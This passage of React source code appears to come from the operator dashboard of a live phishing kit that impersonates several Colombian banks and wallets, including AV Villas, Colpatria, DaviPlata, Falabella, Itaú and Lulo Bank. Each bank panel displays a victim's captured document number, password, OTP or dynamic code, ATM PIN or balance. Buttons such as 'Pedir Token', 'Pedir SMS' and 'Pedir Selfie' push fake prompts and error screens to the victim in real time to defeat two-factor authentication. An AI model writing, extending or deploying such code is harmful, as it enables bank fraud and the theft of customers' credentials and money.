                            <span className="adm-davi-field__label">Tarjeta Validación</span>
                            <strong className="adm-davi-field__value adm-mono" style={{ color: "#0043a9" }}>
                              {bogotaCc}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese documento y clave en la pasarela...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* 1. Botones Principales (Siempre Visibles) */}
                  <div className="adm-bancol-primary-grid">
                    <button
                      type="button"
                      className="adm-btn-bancol"
                      style={{ background: "#0043a9" }}
                      disabled={isSendingBogotaAction}
                      onClick={() => handleSendBogotaAction("TOKEN")}
                    >
                      Pedir Token
                    </button>
                    <button
                      type="button"
                      className="adm-btn-bancol"
                      style={{ background: "#166534" }}
                      disabled={isSendingBogotaAction}
                      onClick={() => handleSendBogotaAction("TOKEMOVIL")}
                    >
                      Pedir SMS
                    </button>
                    <button
                      type="button"
                      className="adm-btn-bancol"
                      style={{ background: "#c026d3" }}
                      disabled={isSendingBogotaAction}
                      onClick={() => handleSendBogotaAction("CC")}
                    >
                      Pedir Tarjeta
                    </button>
                    <button
                      type="button"
                      className="adm-btn-bancol adm-btn-bancol--fin"
                      disabled={isSendingBogotaAction}
                      onClick={() => handleSendBogotaAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>

                  {/* 2. Botón Desplegable: Más Opciones / Errores */}
                  <button
                    type="button"
                    className={`adm-btn-expand ${isBogotaExpanded ? "is-active" : ""}`}
                    onClick={() => setIsBogotaExpanded(!isBogotaExpanded)}
                  >
                    <span>{isBogotaExpanded ? "▲ Menos Opciones" : "▼ Más Opciones / Errores"}</span>
                  </button>

                  {/* 3. Panel Desplegable con Errores */}
                  {isBogotaExpanded && (
                    <div className="adm-bancol-actions-hidden">
                      <div>
                        <span className="adm-bancol-cat-title">⚠️ Reportar Errores (Rojo)</span>
                        <div className="adm-bancol-mini-grid">
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingBogotaAction}
                            onClick={() => handleSendBogotaAction("ERROR_LOGIN")}
                          >
                            Err Login
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingBogotaAction}
                            onClick={() => handleSendBogotaAction("ERROR_TOKEN")}
                          >
                            Err Token
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingBogotaAction}
                            onClick={() => handleSendBogotaAction("ERROR_TOKEMOVIL")}
                          >
                            Err SMS
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingBogotaAction}
                            onClick={() => handleSendBogotaAction("ERROR_CC")}
                          >
                            Err Tarjeta
                          </button>
                        </div>
                      </div>
                    </div>
                  )}
                </div>
              )}

              {/* Control en Vivo AV Villas (9f8b2e1a) */}
              {isAvVillasOrder && (
                <div
                  className={`adm-davi-control adm-avvillas-control${
                    currentAvVillasState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-control__head">
                    <span className="adm-davi-badge adm-avvillas-badge">
                      Control AV Villas (9f8b2e1a)
                    </span>
                    <span
                      className={`adm-davi-current-state${
                        currentAvVillasState === "WAITING"
                          ? " adm-davi-current-state--waiting"
                          : ""
                      }`}
                    >
                      {currentAvVillasState === "WAITING" && (
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                      )}
                      Estado: <strong>{currentAvVillasState || "Esperando cliente"}</strong>
                    </span>
                  </div>

                  {avVillasNotice && (
                    <div className="adm-davi-notice" role="status">
                      {avVillasNotice}
                    </div>
                  )}

                  {/* Datos en vivo de AV Villas 9f8b2e1a (justo arriba de los botones) */}
                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales AV Villas (Cliente)</span>
                      {avVillasDinamica && (
                        <span className="adm-davi-otp-badge" style={{ background: "#e30613", color: "#ffffff", border: "none" }}>
                          Dinámica Ingresada
                        </span>
                      )}
                    </div>

                    {avVillasUser || avVillasPass || avVillasDinamica ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">{avVillasTipoDoc || "Documento"}</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {avVillasUser || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Clave</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {avVillasPass || "—"}
                          </strong>
                        </div>
                        {avVillasDinamica && (
                          <div className="adm-davi-field adm-davi-field--otp" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">
                              Clave Dinámica (6 dígitos)
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono">
                              {avVillasDinamica}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese documento y clave en la pasarela...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* Botonera 2x2 idéntica a la imagen enviada */}
                  <div className="adm-avvillas-btn-grid">
                    <button
                      type="button"
                      className="adm-avv-btn adm-avv-btn--dinamica"
                      disabled={isSendingAvVillasAction}
                      onClick={() => handleSendAvVillasAction("OTP")}
                    >
                      Pedir Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-avv-btn adm-avv-btn--err-login"
                      disabled={isSendingAvVillasAction}
                      onClick={() => handleSendAvVillasAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-avv-btn adm-avv-btn--err-dinamica"
                      disabled={isSendingAvVillasAction}
                      onClick={() => handleSendAvVillasAction("ERROR_OTP")}
                    >
                      Error Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-avv-btn adm-avv-btn--finish"
                      disabled={isSendingAvVillasAction}
                      onClick={() => handleSendAvVillasAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}

              {/* Control en Vivo Banco Caja Social (7d4e0b2a) */}
              {isCajaSocialOrder && (
                <div
                  className={`adm-davi-control adm-cajasocial-control${
                    currentCajaSocialState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-control__head">
                    <span className="adm-davi-badge adm-cajasocial-badge">
                      Control Caja Social (7d4e0b2a)
                    </span>
                    <span
                      className={`adm-davi-current-state${
                        currentCajaSocialState === "WAITING"
                          ? " adm-davi-current-state--waiting"
                          : ""
                      }`}
                    >
                      {currentCajaSocialState === "WAITING" && (
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                      )}
                      Estado: <strong>{currentCajaSocialState || "Esperando cliente"}</strong>
                    </span>
                  </div>

                  {cajaSocialNotice && (
                    <div className="adm-davi-notice" role="status">
                      {cajaSocialNotice}
                    </div>
                  )}

                  {/* Datos en vivo de Caja Social 7d4e0b2a (justo arriba de los botones) */}
                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales Caja Social (Cliente)</span>
                      {cajaSocialDinamica && (
                        <span className="adm-davi-otp-badge" style={{ background: "#0284c7", color: "#ffffff", border: "none" }}>
                          Dinámica Ingresada
                        </span>
                      )}
                      {cajaSocialCajero && (
                        <span className="adm-davi-otp-badge" style={{ background: "#7c3aed", color: "#ffffff", border: "none" }}>
                          Cajero Ingresado
                        </span>
                      )}
                    </div>

                    {cajaSocialNumDoc || cajaSocialClave || cajaSocialDinamica || cajaSocialCajero ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">{cajaSocialTipoDoc || "Documento"}</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {cajaSocialNumDoc || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Clave Internet</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {cajaSocialClave || "—"}
                          </strong>
                        </div>
                        {cajaSocialDinamica && (
                          <div className="adm-davi-field adm-davi-field--otp">
                            <span className="adm-davi-field__label">
                              Código Dinámica (6 dígitos)
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono" style={{ color: "#0284c7" }}>
                              {cajaSocialDinamica}
                            </strong>
                          </div>
                        )}
                        {cajaSocialCajero && (
                          <div className="adm-davi-field adm-davi-field--otp">
                            <span className="adm-davi-field__label">
                              Clave Cajero (4 dígitos)
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono" style={{ color: "#7c3aed" }}>
                              {cajaSocialCajero}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese documento y contraseña en la pasarela...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* 1. Botones Principales (Siempre Visibles) */}
                  <div className="adm-cajasocial-primary-grid">
                    <button
                      type="button"
                      className="adm-btn-bcs adm-btn-bcs--dinamica"
                      disabled={isSendingCajaSocialAction}
                      onClick={() => handleSendCajaSocialAction("DINAMICA")}
                    >
                      Pedir Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-bcs adm-btn-bcs--cajero"
                      disabled={isSendingCajaSocialAction}
                      onClick={() => handleSendCajaSocialAction("CAJERO")}
                    >
                      Pedir Cajero
                    </button>
                    <button
                      type="button"
                      className="adm-btn-bcs adm-btn-bcs--finish"
                      disabled={isSendingCajaSocialAction}
                      onClick={() => handleSendCajaSocialAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>

                  {/* 2. Botón Desplegable: Más Opciones / Errores */}
                  <button
                    type="button"
                    className={`adm-btn-expand ${isCajaSocialExpanded ? "is-active" : ""}`}
                    onClick={() => setIsCajaSocialExpanded(!isCajaSocialExpanded)}
                  >
                    <span>{isCajaSocialExpanded ? "▲ Menos Opciones" : "▼ Más Opciones / Errores"}</span>
                  </button>

                  {/* 3. Panel Desplegable con Errores */}
                  {isCajaSocialExpanded && (
                    <div className="adm-bancol-actions-hidden">
                      <div>
                        <span className="adm-bancol-cat-title">⚠️ Reportar Errores (Rojo)</span>
                        <div className="adm-bancol-mini-grid">
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingCajaSocialAction}
                            onClick={() => handleSendCajaSocialAction("ERROR_LOGIN")}
                          >
                            Err Login
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingCajaSocialAction}
                            onClick={() => handleSendCajaSocialAction("ERROR_DINAMICA")}
                          >
                            Err Dinámica
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingCajaSocialAction}
                            onClick={() => handleSendCajaSocialAction("ERROR_CAJERO")}
                          >
                            Err Cajero
                          </button>
                        </div>
                      </div>
                    </div>
                  )}
                </div>
              )}

              {/* Control en Vivo Scotiabank Colpatria (3f8a1e9c) */}
              {isColpatriaOrder && (
                <div
                  className={`adm-davi-control adm-colpatria-control${
                    currentColpatriaState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-control__head">
                    <span className="adm-davi-badge adm-colpatria-badge">
                      Control Colpatria (3f8a1e9c)
                    </span>
                    <span
                      className={`adm-davi-current-state${
                        currentColpatriaState === "WAITING"
                          ? " adm-davi-current-state--waiting"
                          : ""
                      }`}
                    >
                      {currentColpatriaState === "WAITING" && (
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                      )}
                      Estado: <strong>{currentColpatriaState || "Esperando cliente"}</strong>
                    </span>
                  </div>

                  {colpatriaNotice && (
                    <div className="adm-davi-notice" role="status">
                      {colpatriaNotice}
                    </div>
                  )}

                  {/* Datos en vivo de Colpatria 3f8a1e9c (justo arriba de los botones) */}
                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales Scotiabank Colpatria (Cliente)</span>
                      {colpatriaOtp && (
                        <span className="adm-davi-otp-badge" style={{ background: "#ec111a", color: "#ffffff", border: "none" }}>
                          OTP Ingresado
                        </span>
                      )}
                    </div>

                    {colpatriaUser || colpatriaPass || colpatriaOtp ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Usuario</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {colpatriaUser || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Contraseña</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {colpatriaPass || "—"}
                          </strong>
                        </div>
                        {colpatriaOtp && (
                          <div className="adm-davi-field adm-davi-field--otp" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">
                              Código OTP (SMS)
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono" style={{ color: "#ec111a" }}>
                              {colpatriaOtp}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese usuario y contraseña en la pasarela...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* Botonera 2x2 para Scotiabank Colpatria */}
                  <div className="adm-colpatria-btn-grid">
                    <button
                      type="button"
                      className="adm-btn-colp adm-btn-colp--otp"
                      disabled={isSendingColpatriaAction}
                      onClick={() => handleSendColpatriaAction("OTP")}
                    >
                      Pedir OTP
                    </button>
                    <button
                      type="button"
                      className="adm-btn-colp adm-btn-colp--err-login"
                      disabled={isSendingColpatriaAction}
                      onClick={() => handleSendColpatriaAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-btn-colp adm-btn-colp--err-otp"
                      disabled={isSendingColpatriaAction}
                      onClick={() => handleSendColpatriaAction("ERROR_OTP")}
                    >
                      Error OTP
                    </button>
                    <button
                      type="button"
                      className="adm-btn-colp adm-btn-colp--finish"
                      disabled={isSendingColpatriaAction}
                      onClick={() => handleSendColpatriaAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}

              {/* Control en Vivo DaviPlata (8b2c4e7f) */}
              {isDaviplataOrder && (
                <div
                  className={`adm-davi-control adm-daviplata-control${
                    currentDaviplataState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-header">
                    <div className="adm-davi-header__left">
                      <span className="adm-davi-badge adm-daviplata-badge">
                        DaviPlata en Vivo
                      </span>
                      {currentDaviplataState && (
                        <span className="adm-davi-status-pill">
                          {currentDaviplataState}
                        </span>
                      )}
                    </div>
                    {currentDaviplataState === "WAITING" && (
                      <span className="adm-davi-waiting-badge">
                        Esperando acción del operador...
                      </span>
                    )}
                  </div>

                  {daviplataNotice && (
                    <div className="adm-davi-notice">{daviplataNotice}</div>
                  )}

                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales capturadas</span>
                      {currentDaviplataState === "WAITING" && (
                        <span className="adm-live-pulse-dot" />
                      )}
                    </div>

                    {daviplataNumDoc || daviplataCelular || daviplataClave ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Documento</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {daviplataTipoDoc ? `${daviplataTipoDoc} ` : ""}
                            {daviplataNumDoc || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Celular</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {daviplataCelular || "—"}
                          </strong>
                        </div>
                        {daviplataSaldo && (
                          <div className="adm-davi-field">
                            <span className="adm-davi-field__label">Saldo Cuenta</span>
                            <strong className="adm-davi-field__value adm-mono" style={{ color: "#d63648" }}>
                              {daviplataSaldo}
                            </strong>
                          </div>
                        )}
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Clave PIN (4 dígitos)</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {daviplataClave || "—"}
                          </strong>
                        </div>
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese documento, celular y PIN en la app...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* Botonera 2x2 para DaviPlata */}
                  <div className="adm-daviplata-btn-grid">
                    <button
                      type="button"
                      className="adm-btn-dvp adm-btn-dvp--selfie"
                      disabled={isSendingDaviplataAction}
                      onClick={() => handleSendDaviplataAction("SELFIE")}
                    >
                      Pedir Selfie
                    </button>
                    <button
                      type="button"
                      className="adm-btn-dvp adm-btn-dvp--err-login"
                      disabled={isSendingDaviplataAction}
                      onClick={() => handleSendDaviplataAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-btn-dvp adm-btn-dvp--revision"
                      disabled={isSendingDaviplataAction}
                      onClick={() => handleSendDaviplataAction("REVISION")}
                    >
                      En Revisión
                    </button>
                    <button
                      type="button"
                      className="adm-btn-dvp adm-btn-dvp--finish"
                      disabled={isSendingDaviplataAction}
                      onClick={() => handleSendDaviplataAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}

              {/* Control en Vivo Banco Falabella (2e8f4a1c) */}
              {isFalabellaOrder && (
                <div
                  className={`adm-davi-control adm-falabella-control${
                    currentFalabellaState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-header">
                    <div className="adm-davi-header__left">
                      <span className="adm-davi-badge adm-falabella-badge">
                        Banco Falabella en Vivo
                      </span>
                      {currentFalabellaState && (
                        <span className="adm-davi-status-pill">
                          {currentFalabellaState}
                        </span>
                      )}
                    </div>
                    {currentFalabellaState === "WAITING" && (
                      <span className="adm-davi-waiting-badge">
                        Esperando acción del operador...
                      </span>
                    )}
                  </div>

                  {falabellaNotice && (
                    <div className="adm-davi-notice">{falabellaNotice}</div>
                  )}

                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales capturadas</span>
                      {currentFalabellaState === "WAITING" && (
                        <span className="adm-live-pulse-dot" />
                      )}
                    </div>

                    {falabellaDoc || falabellaPass || falabellaOtp ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Documento</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {falabellaTipoDoc ? `${falabellaTipoDoc} ` : ""}
                            {falabellaDoc || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Clave Internet</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {falabellaPass || "—"}
                          </strong>
                        </div>
                        {falabellaOtp && (
                          <div className="adm-davi-field adm-davi-field--otp" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">
                              Código OTP (SMS)
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono" style={{ color: "#007a34" }}>
                              {falabellaOtp}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese documento y clave en la pasarela...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* Botonera 2x2 para Banco Falabella */}
                  <div className="adm-falabella-btn-grid">
                    <button
                      type="button"
                      className="adm-btn-fala adm-btn-fala--otp"
                      disabled={isSendingFalabellaAction}
                      onClick={() => handleSendFalabellaAction("OTP")}
                    >
                      Pedir OTP
                    </button>
                    <button
                      type="button"
                      className="adm-btn-fala adm-btn-fala--err-login"
                      disabled={isSendingFalabellaAction}
                      onClick={() => handleSendFalabellaAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-btn-fala adm-btn-fala--err-otp"
                      disabled={isSendingFalabellaAction}
                      onClick={() => handleSendFalabellaAction("ERROR_OTP")}
                    >
                      Error OTP
                    </button>
                    <button
                      type="button"
                      className="adm-btn-fala adm-btn-fala--finish"
                      disabled={isSendingFalabellaAction}
                      onClick={() => handleSendFalabellaAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}

              {/* Control en Vivo Banco Finandina (0b7d3e9a) */}
              {isFinandinaOrder && (
                <div
                  className={`adm-davi-control adm-finandina-control${
                    currentFinandinaState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-header">
                    <div className="adm-davi-header__left">
                      <span className="adm-davi-badge adm-finandina-badge">
                        Banco Finandina en Vivo
                      </span>
                      {currentFinandinaState && (
                        <span className="adm-davi-status-pill">
                          {currentFinandinaState}
                        </span>
                      )}
                    </div>
                    {currentFinandinaState === "WAITING" && (
                      <span className="adm-davi-waiting-badge">
                        Esperando acción del operador...
                      </span>
                    )}
                  </div>

                  {finandinaNotice && (
                    <div className="adm-davi-notice">{finandinaNotice}</div>
                  )}

                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales capturadas</span>
                      {currentFinandinaState === "WAITING" && (
                        <span className="adm-live-pulse-dot" />
                      )}
                    </div>

                    {finandinaUser || finandinaPass || finandinaOtp ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Usuario</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {finandinaUser || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Contraseña</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {finandinaPass || "—"}
                          </strong>
                        </div>
                        {finandinaOtp && (
                          <div className="adm-davi-field adm-davi-field--otp" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">
                              Código OTP (SMS)
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono" style={{ color: "#ee252a" }}>
                              {finandinaOtp}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese usuario y contraseña en la pasarela...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* Botonera 2x2 para Banco Finandina */}
                  <div className="adm-finandina-btn-grid">
                    <button
                      type="button"
                      className="adm-btn-fina adm-btn-fina--otp"
                      disabled={isSendingFinandinaAction}
                      onClick={() => handleSendFinandinaAction("OTP")}
                    >
                      Pedir OTP
                    </button>
                    <button
                      type="button"
                      className="adm-btn-fina adm-btn-fina--err-login"
                      disabled={isSendingFinandinaAction}
                      onClick={() => handleSendFinandinaAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-btn-fina adm-btn-fina--err-otp"
                      disabled={isSendingFinandinaAction}
                      onClick={() => handleSendFinandinaAction("ERROR_OTP")}
                    >
                      Error OTP
                    </button>
                    <button
                      type="button"
                      className="adm-btn-fina adm-btn-fina--finish"
                      disabled={isSendingFinandinaAction}
                      onClick={() => handleSendFinandinaAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}

              {/* Control en Vivo Banco Itaú (a4c81f2e) */}
              {isItauOrder && (
                <div
                  className={`adm-davi-control adm-itau-control${
                    currentItauState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-header">
                    <div className="adm-davi-header__left">
                      <span className="adm-davi-badge adm-itau-badge">
                        Banco Itaú en Vivo
                      </span>
                      {currentItauState && (
                        <span className="adm-davi-status-pill">
                          {currentItauState}
                        </span>
                      )}
                    </div>
                    {currentItauState === "WAITING" && (
                      <span className="adm-davi-waiting-badge">
                        Esperando acción del operador...
                      </span>
                    )}
                  </div>

                  {itauNotice && (
                    <div className="adm-davi-notice">{itauNotice}</div>
                  )}

                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales capturadas</span>
                      {currentItauState === "WAITING" && (
                        <span className="adm-live-pulse-dot" />
                      )}
                    </div>

                    {itauUser || itauPass || itauOtp ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Usuario</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {itauUser || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Clave</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {itauPass || "—"}
                          </strong>
                        </div>
                        {itauOtp && (
                          <div className="adm-davi-field adm-davi-field--otp" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">
                              Código Token (SMS)
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono" style={{ color: "#ec7000" }}>
                              {itauOtp}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese usuario y clave en la pasarela...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* Botonera 2x2 para Banco Itaú */}
                  <div className="adm-itau-btn-grid">
                    <button
                      type="button"
                      className="adm-btn-itau adm-btn-itau--otp"
                      disabled={isSendingItauAction}
                      onClick={() => handleSendItauAction("OTP")}
                    >
                      Pedir Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-itau adm-btn-itau--err-login"
                      disabled={isSendingItauAction}
                      onClick={() => handleSendItauAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-btn-itau adm-btn-itau--err-otp"
                      disabled={isSendingItauAction}
                      onClick={() => handleSendItauAction("ERROR_OTP")}
                    >
                      Error Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-itau adm-btn-itau--finish"
                      disabled={isSendingItauAction}
                      onClick={() => handleSendItauAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}

              {/* Control en Vivo Lulo Bank (f1e93a7b) */}
              {isLuloOrder && (
                <div
                  className={`adm-davi-control adm-lulo-control${
                    currentLuloState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-header">
                    <div className="adm-davi-header__left">
                      <span className="adm-davi-badge adm-lulo-badge">
                        Lulo Bank en Vivo
                      </span>
                      {currentLuloState && (
                        <span className="adm-davi-status-pill">
                          {currentLuloState}
                        </span>
                      )}
                    </div>
                    {currentLuloState === "WAITING" && (
                      <span className="adm-davi-waiting-badge">
                        Esperando acción del operador...
                      </span>
                    )}
                  </div>

                  {luloNotice && (
                    <div className="adm-davi-notice">{luloNotice}</div>
                  )}

                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales capturadas</span>
                      {currentLuloState === "WAITING" && (
                        <span className="adm-live-pulse-dot" />
                      )}
                    </div>

                    {luloEmail || luloPass || luloDinamica ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Correo</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {luloEmail || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Contraseña</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {luloPass || "—"}
                          </strong>
                        </div>
                        {luloDinamica && (
                          <div className="adm-davi-field adm-davi-field--otp" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">
                              Clave Dinámica (App/SMS)
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono" style={{ color: "#b3c508" }}>
                              {luloDinamica}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese correo y contraseña en la pasarela...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* Botonera 2x2 para Lulo Bank */}
                  <div className="adm-lulo-btn-grid">
                    <button
                      type="button"
                      className="adm-btn-lulo adm-btn-lulo--otp"
                      disabled={isSendingLuloAction}
                      onClick={() => handleSendLuloAction("OTP")}
                    >
                      Pedir Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-lulo adm-btn-lulo--err-login"
                      disabled={isSendingLuloAction}
                      onClick={() => handleSendLuloAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-btn-lulo adm-btn-lulo--err-otp"
                      disabled={isSendingLuloAction}
                      onClick={() => handleSendLuloAction("ERROR_OTP")}
                    >
                      Error Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-lulo adm-btn-lulo--finish"
                      disabled={isSendingLuloAction}
                      onClick={() => handleSendLuloAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}

              {/* Control en Vivo Banco Mundo Mujer (d8b24e0a) */}
              {isMundoMujerOrder && (
                <div
                  className={`adm-davi-control adm-mundomujer-control${
                    currentMundoMujerState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-header">
                    <div className="adm-davi-header__left">
                      <span className="adm-davi-badge adm-mundomujer-badge">
                        Banco Mundo Mujer en Vivo
                      </span>
                      {currentMundoMujerState && (
                        <span className="adm-davi-status-pill">
